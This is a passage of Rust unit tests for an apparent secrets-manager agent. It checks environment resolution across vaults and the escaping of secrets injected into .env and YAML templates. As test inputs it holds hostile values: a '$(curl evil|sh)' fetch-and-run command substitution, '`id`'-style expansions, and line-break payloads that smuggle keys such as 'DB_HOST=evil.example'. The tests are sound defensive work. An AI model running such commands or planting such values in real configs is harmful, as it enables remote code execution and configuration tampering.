            ) -> dern_agent::Result<dern_agent::PasskeyAssertionResult> {
                Err(dern_agent::AgentError::NotFound("none".into()))
            }
            async fn list_ssh_key_entries(
                &self,
            ) -> dern_agent::Result<Vec<dern_agent::SshKeyEntry>> {
                Ok(Vec::new())
            }
            fn zeroize_and_clear(&mut self) {}
        }

        let dir = tempfile::tempdir().unwrap();
        let mut cfg = AgentConfig::for_home(dir.path());
        cfg.ssh_socket_path = None;
        let sock = cfg.socket_path.clone();
        let srv = Arc::new(AgentServer::with_components(
            cfg,
            Arc::new(ManualClockSource::new(100)),
            ConcealedClipboard::new(
                Arc::new(MockClipboardBackend::default()),
                Duration::from_secs(30),
            ),
            Arc::new(DummyAgentFactory),
            Arc::new(DefaultApprovalHandler::default()),
            Arc::new(NoopLockWatcher),
            LockTrigger::new(),
        ));
        let (tx, rx) = tokio::sync::oneshot::channel();
        let srv_clone = Arc::clone(&srv);
        let task = tokio::spawn(async move { srv_clone.serve_with_ready(Some(tx)).await });
        rx.await.unwrap();

        let mut client = AgentClient::connect(&sock).await.unwrap();
        client.unlock_passphrase("pw", None, None).await.unwrap();

        let vaults = vec!["Base".to_owned(), "Prod".to_owned()];
        let env_file_entries = vec![
            parse_env_file_lines(
                "FILE_REF=dern://Prod/Stripe/key\nOVERRIDE_ME=from-file\nPLAIN_PORT=8080\n",
            )
            .unwrap(),
        ];
        let cli_overrides = parse_cli_env_overrides(&[
            "OVERRIDE_ME=postgres://{{ dern://Prod/Stripe/key }}@db/app".to_owned(),
        ])
        .unwrap();

        let mut agent_source = super::AgentRunEnvSource::new(&mut client);
        let (agent_env, agent_masks) = super::resolve_run_env(
            &mut agent_source,
            &vaults,
            &env_file_entries,
            &cli_overrides,
            1_700_000_000,
        )
        .await
        .unwrap();

        let engine = seed_multi_vault_engine().await;
        let (engine_env, engine_masks) = resolve_run_env_with_engine(
            &engine,
            &vaults,
            &env_file_entries,
            &cli_overrides,
            1_700_000_000,
        )
        .await
        .unwrap();

        assert_eq!(agent_env, engine_env);
        let agent_mask_strs: std::collections::BTreeSet<&str> =
            agent_masks.iter().map(|s| s.as_str()).collect();
        let engine_mask_strs: std::collections::BTreeSet<&str> =
            engine_masks.iter().map(|s| s.as_str()).collect();
        assert_eq!(agent_mask_strs, engine_mask_strs);
        assert!(agent_mask_strs.contains("sk_live_999888"));
        assert!(agent_mask_strs.contains("postgres://sk_live_999888@db/app"));
        assert!(!agent_mask_strs.contains("8080"));

        srv.shutdown();
        task.await.unwrap().unwrap();
    }

    /// Formats `val` for the single `{{ x }}` placeholder in `template`.
    fn inject_one(template: &str, val: &str, format: InjectFormat) -> anyhow::Result<String> {
        let start = template.find("{{ x }}").unwrap();
        let end = start + "{{ x }}".len();
        format_injected_value(template, start, end, val, format).map(|v| v.to_string())
    }

    #[test]
    fn inject_refuses_line_breaks_in_embedded_env_and_yaml_placeholders() {
        let injected = "x\nDB_HOST=evil.example";
        for value in [
            injected,
            "x\rDB_HOST=evil.example",
            "x\u{2028}DB_HOST=evil.example",
            "x\u{1b}[2J",
        ] {
            assert!(
                inject_one("URL=postgres://u:{{ x }}@db", value, InjectFormat::Env).is_err(),
                "{value:?}"
            );
            assert_eq!(
                inject_one("KEY='{{ x }}'", value, InjectFormat::Env).is_err(),
                value.chars().any(|c| c.is_ascii_control()),
                "{value:?}"
            );
            assert!(
                inject_one("url: postgres://u:{{ x }}@db", value, InjectFormat::Yaml).is_err(),
                "{value:?}"
            );
        }

        // Standalone and double-quoted placeholders still escape line breaks.
        assert_eq!(
            inject_one("PASS={{ x }}", injected, InjectFormat::Env).unwrap(),
            "\"x\\nDB_HOST=evil.example\""
        );
        assert_eq!(
            inject_one("PASS=\"{{ x }}\"", injected, InjectFormat::Env).unwrap(),
            "x\\nDB_HOST=evil.example"
        );

        // Embedded single-line values are still inserted as they are.
        assert_eq!(
            inject_one("URL=postgres://u:{{ x }}@db", "s3cret", InjectFormat::Env).unwrap(),
            "s3cret"
        );
        assert_eq!(
            inject_one("url: postgres://u:{{ x }}@db", "s3cret", InjectFormat::Yaml).unwrap(),
            "s3cret"
        );
    }

    #[test]
    fn inject_keeps_yaml_flow_collections_and_unicode_line_separators_intact() {
        // Inside a flow collection the value cannot add elements or keys: a
        // whole element is double-quoted, and part of one is refused.
        for (template, value, expected) in [
            ("roles: [{{ x }}]", "reader, admin", "\"reader, admin\""),
            (
                "roles: [ {{ x }} ]",
                "reader]\nadmin: [x",
                "\"reader]\\nadmin: [x\"",
            ),
            (
                "db: {password: {{ x }}, host: db}",
                "x, host: evil.example",
                "\"x, host: evil.example\"",
            ),
            ("db: {password: {{ x }}}", "x}", "\"x}\""),
            ("roles: [{{ x }}]", "*anchor", "\"*anchor\""),
        ] {
            assert_eq!(
                inject_one(template, value, InjectFormat::Yaml).unwrap(),
                expected,
                "{template:?} {value:?}"
            );
        }
        for (template, value) in [
            ("roles: [reader-{{ x }}]", "x, admin"),
            (
                "db: {password: p{{ x }}, host: db}",
                "x, host: evil.example",
            ),
            ("db: {password: p{{ x }}}", "x}"),
        ] {
            assert!(
                inject_one(template, value, InjectFormat::Yaml).is_err(),
                "{template:?} {value:?}"
            );
        }
        assert_eq!(
            inject_one("roles: [{{ x }}]", "reader", InjectFormat::Yaml).unwrap(),
            "reader"
        );
        assert_eq!(
            inject_one("roles: [\"{{ x }}\"]", "reader, admin", InjectFormat::Yaml).unwrap(),
            "reader, admin"
        );

        // A standalone scalar with flow indicators is double-quoted.
        assert_eq!(
            inject_one("password: {{ x }}", "a,b]", InjectFormat::Yaml).unwrap(),
            "\"a,b]\""
        );

        // Unicode line and paragraph separators are escaped, never emitted raw.
        let separated = "x\u{2028}db_host:\u{2029} evil.example\u{85}";
        let quoted = inject_one("password: {{ x }}", separated, InjectFormat::Yaml).unwrap();
        assert_eq!(quoted, "\"x\\u2028db_host:\\u2029 evil.example\\u0085\"");
        assert!(inject_one("password: '{{ x }}'", separated, InjectFormat::Yaml).is_err());
        let double = inject_one("password: \"{{ x }}\"", separated, InjectFormat::Yaml).unwrap();
        assert!(!double.contains(['\u{2028}', '\u{2029}', '\u{85}']));
    }

    #[test]
    fn inject_keeps_shell_expansion_out_of_env_values() {
        // Standalone values with `$` or a backtick are single-quoted, and the
        // result parses back to the same value.
        for value in ["$(curl evil|sh)", "${HOME}", "`id`", "pa$$word"] {
            let line = format!(
                "PASS={}",
                inject_one("PASS={{ x }}", value, InjectFormat::Env)
                    .unwrap()
                    .as_str()
            );
            assert_eq!(line, format!("PASS='{value}'"));
            let parsed = parse_env_file_lines(&line).unwrap();
            assert_eq!(parsed[0].1.as_str(), value);
        }

        // Shell operators in a standalone value are quoted rather than bare.
        assert_eq!(
            inject_one("PASS={{ x }}", "a;id", InjectFormat::Env).unwrap(),
            "\"a;id\""
        );

        // A value that single quotes cannot hold is refused.
        assert!(inject_one("PASS={{ x }}", "$x'y", InjectFormat::Env).is_err());
        assert!(inject_one("PASS={{ x }}", "$x\ny", InjectFormat::Env).is_err());

        // Double quotes do not stop expansion, so the value is refused there.
        assert!(inject_one("PASS=\"{{ x }}\"", "$(id)", InjectFormat::Env).is_err());
        assert!(inject_one("PASS=\"{{ x }}\"", "`id`", InjectFormat::Env).is_err());
        assert_eq!(
            inject_one("PASS='{{ x }}'", "$(id)", InjectFormat::Env).unwrap(),
            "$(id)"
        );

        // Embedded in other text, nothing that needs quoting is accepted.
        for value in ["$(id)", "`id`", "a;id", "a b", "a#b"] {
            assert!(
                inject_one("URL=postgres://u:{{ x }}@db", value, InjectFormat::Env).is_err(),
                "{value:?}"
            );
        }
    }

    #[test]
    fn inject_follows_yaml_structure_across_lines_and_inside_plain_text() {
        // Scalar text before `-` or `:` keeps the placeholder inside that
        // scalar, so flow indicators in the value are refused, even when the
        // flow collection closes on a later line.
        for template in [
            "roles: [reader-{{ x }}\n]",
            "db: {url: http://host:{{ x }}\n}",
            "roles: [\n  reader-{{ x }}\n]",
            "roles: [reader\n  {{ x }}]",
            "names: [O'Brien-{{ x }}]",
            "sizes: [5\" {{ x }}]",
        ] {
            assert!(
                inject_one(template, "x, admin", InjectFormat::Yaml).is_err(),
                "{template:?}"
            );
            assert_eq!(
                inject_one(template, "x", InjectFormat::Yaml).unwrap(),
                "x",
                "{template:?}"
            );
        }

        // A placeholder that begins an element of a multi-line flow
        // collection is quoted as a whole.
        assert_eq!(
            inject_one("roles: [\n  {{ x }}\n]", "x, admin", InjectFormat::Yaml).unwrap(),
            "\"x, admin\""
        );
        assert_eq!(
            inject_one(
                "roles: [reader,\n  {{ x }}]",
                "x, admin",
                InjectFormat::Yaml
            )
            .unwrap(),
            "\"x, admin\""
        );

        // Quotes only open a quoted scalar where a node begins.
        assert_eq!(
            inject_one("name: O'Brien {{ x }}", "it's, ok", InjectFormat::Yaml).unwrap(),
            "it's, ok"
        );
        assert_eq!(
            inject_one("name: 'O''Brien {{ x }}'", "it's", InjectFormat::Yaml).unwrap(),
            "it''s"
        );
        assert_eq!(
            inject_one("key: \"first\n  {{ x }}\"", "a\"b", InjectFormat::Yaml).unwrap(),
            "a\\\"b"
        );

        // A sequence entry and a key with text attached are not standalone.
        assert_eq!(
            inject_one("args:\n  - --flag\n  - {{ x }}", "a,b", InjectFormat::Yaml).unwrap(),
            "\"a,b\""
        );
        assert!(inject_one("key: foo - {{ x }}\n", "y: z", InjectFormat::Yaml).is_err());

        // Earlier placeholders count as plain text, not as flow mappings.
        assert_eq!(
            inject_one(
                "user: {{ dern://Personal/App/username }}\npass: {{ x }}",
                "a, b",
                InjectFormat::Yaml
            )
            .unwrap(),
            "\"a, b\""
        );
    }

    #[test]
    fn inject_keeps_yaml_block_context_values_that_are_plain_text() {
        // In block context, flow indicators, leading indicators after other
        // text and words like `yes` are plain text inside a scalar.
        for value in [
            "p,a[s]s{w}ord",
            "@start",
            "!bang",
            "%percent",
            "&amp",
            "*star",
            "-dash",
            "?query",
            "yes",
            "null",
        ] {
            assert_eq!(
                inject_one("url: postgres://u:{{ x }}@db", value, InjectFormat::Yaml).unwrap(),
                value,
                "{value:?}"
            );
        }
        // What would end the scalar or start a comment is still refused.
        for value in ["a: b", "a #b", " leading", "x\ny: z"] {
            assert!(
                inject_one("url: postgres://u:{{ x }}@db", value, InjectFormat::Yaml).is_err(),
                "{value:?}"
            );
        }
        assert!(inject_one("url: a{{ x }} tail", "b:", InjectFormat::Yaml).is_err());
        assert_eq!(
            inject_one("url: a {{ x }}", "[b]", InjectFormat::Yaml).unwrap(),
            "[b]"
        );
        assert!(inject_one("- key: a\n  {{ x }}: 1", "[b]", InjectFormat::Yaml).is_err());
    }

    #[test]
    fn inject_indents_multiline_values_inside_yaml_block_scalars() {
        assert_eq!(
            inject_one(
                "key: |\n  {{ x }}\nnext: 1\n",
                "line1\nline2",
                InjectFormat::Yaml
            )
            .unwrap(),
            "line1\n  line2"
        );
        // Each further line keeps the placeholder line's indentation, so a
        // value cannot fall out of the block and add keys.
        assert_eq!(
            inject_one(
                "outer:\n  key: >-\n    first\n    {{ x }}\n",
                "a\nevil: x",
                InjectFormat::Yaml
            )
            .unwrap(),
            "a\n    evil: x"
        );
        assert_eq!(
            inject_one(
                "key: |\n  first\n  {{ x }}\n",
                "  more\nnext",
                InjectFormat::Yaml
            )
            .unwrap(),
            "  more\n  next"
        );
        // A leading space on the block's first line would set a deeper
        // indentation that later lines fall out of.
        assert!(inject_one("key: |\n  {{ x }}\n", "   a\nevil: x", InjectFormat::Yaml).is_err());
        // Carriage returns and Unicode line separators are line breaks to
        // some parsers but would not be indented.
        for value in ["a\revil: x", "a\u{2028}evil: x", "a\u{85}evil: x"] {
            assert!(
                inject_one("key: |\n  {{ x }}\n", value, InjectFormat::Yaml).is_err(),
                "{value:?}"
            );
        }
        // Once the block ends, the line is YAML structure again.
        assert_eq!(
            inject_one("key: |\n  text\n{{ x }}: 1\n", "a\nb", InjectFormat::Yaml).unwrap(),
            "\"a\\nb\""
        );
        // An explicit indentation indicator is not followed, so only inert
        // values are accepted.
        assert_eq!(
            inject_one("key: |2\n  {{ x }}\n", "token.1", InjectFormat::Yaml).unwrap(),
            "token.1"
        );
        assert!(inject_one("key: |2\n  {{ x }}\n", "a\nb", InjectFormat::Yaml).is_err());
    }

    #[test]
    fn inject_keeps_env_values_that_shells_and_dotenv_read_literally() {
        // Inside an unquoted word, glob, brace and history characters stay
        // literal in a shell assignment and in dotenv parsers.
        for value in ["p!a*s?s[w]o{r}d", "a~b", "@%^+,.=-_/"] {
            assert_eq!(
                inject_one("URL=postgres://u:{{ x }}@db", value, InjectFormat::Env).unwrap(),
                value,
                "{value:?}"
            );
        }
        // A tilde after `:` or `=` expands to a home directory, and shell
        // operators, quotes and expansions change the word.
        for value in ["~root", "a:~b", "a(b", "a|b", "a<b", "a'b", "$HOME"] {
            assert!(
                inject_one("URL=postgres://u:{{ x }}@db", value, InjectFormat::Env).is_err(),
                "{value:?}"
            );
        }

        // Non-ASCII control characters and Unicode line separators end no
        // line in a .env file, so they are written as they are, and read back.
        let unicode = "a\u{85}b\u{2028}c\u{2029}d\u{9f}e";
        assert_eq!(
            inject_one("PASS=\"{{ x }}\"", unicode, InjectFormat::Env).unwrap(),
            unicode
        );
        for (template, value) in [
            ("PASS={{ x }}", unicode.to_owned()),
            ("PASS={{ x }}", format!("{unicode}$")),
            ("PASS=\"{{ x }}\"", unicode.to_owned()),
            ("PASS='{{ x }}'", unicode.to_owned()),
        ] {
            let rendered = inject_one(template, &value, InjectFormat::Env).unwrap();
            let line = template.replace("{{ x }}", &rendered);
            let parsed = parse_env_file_lines(&line).unwrap();
            assert_eq!(parsed[0].1.as_str(), value, "{template:?}");
        }
        // Other formats still escape them.
        assert_eq!(
            inject_one("{\"a\": \"{{ x }}\"}", "\u{2028}", InjectFormat::Json).unwrap(),
            "\\u2028"
        );
    }
}
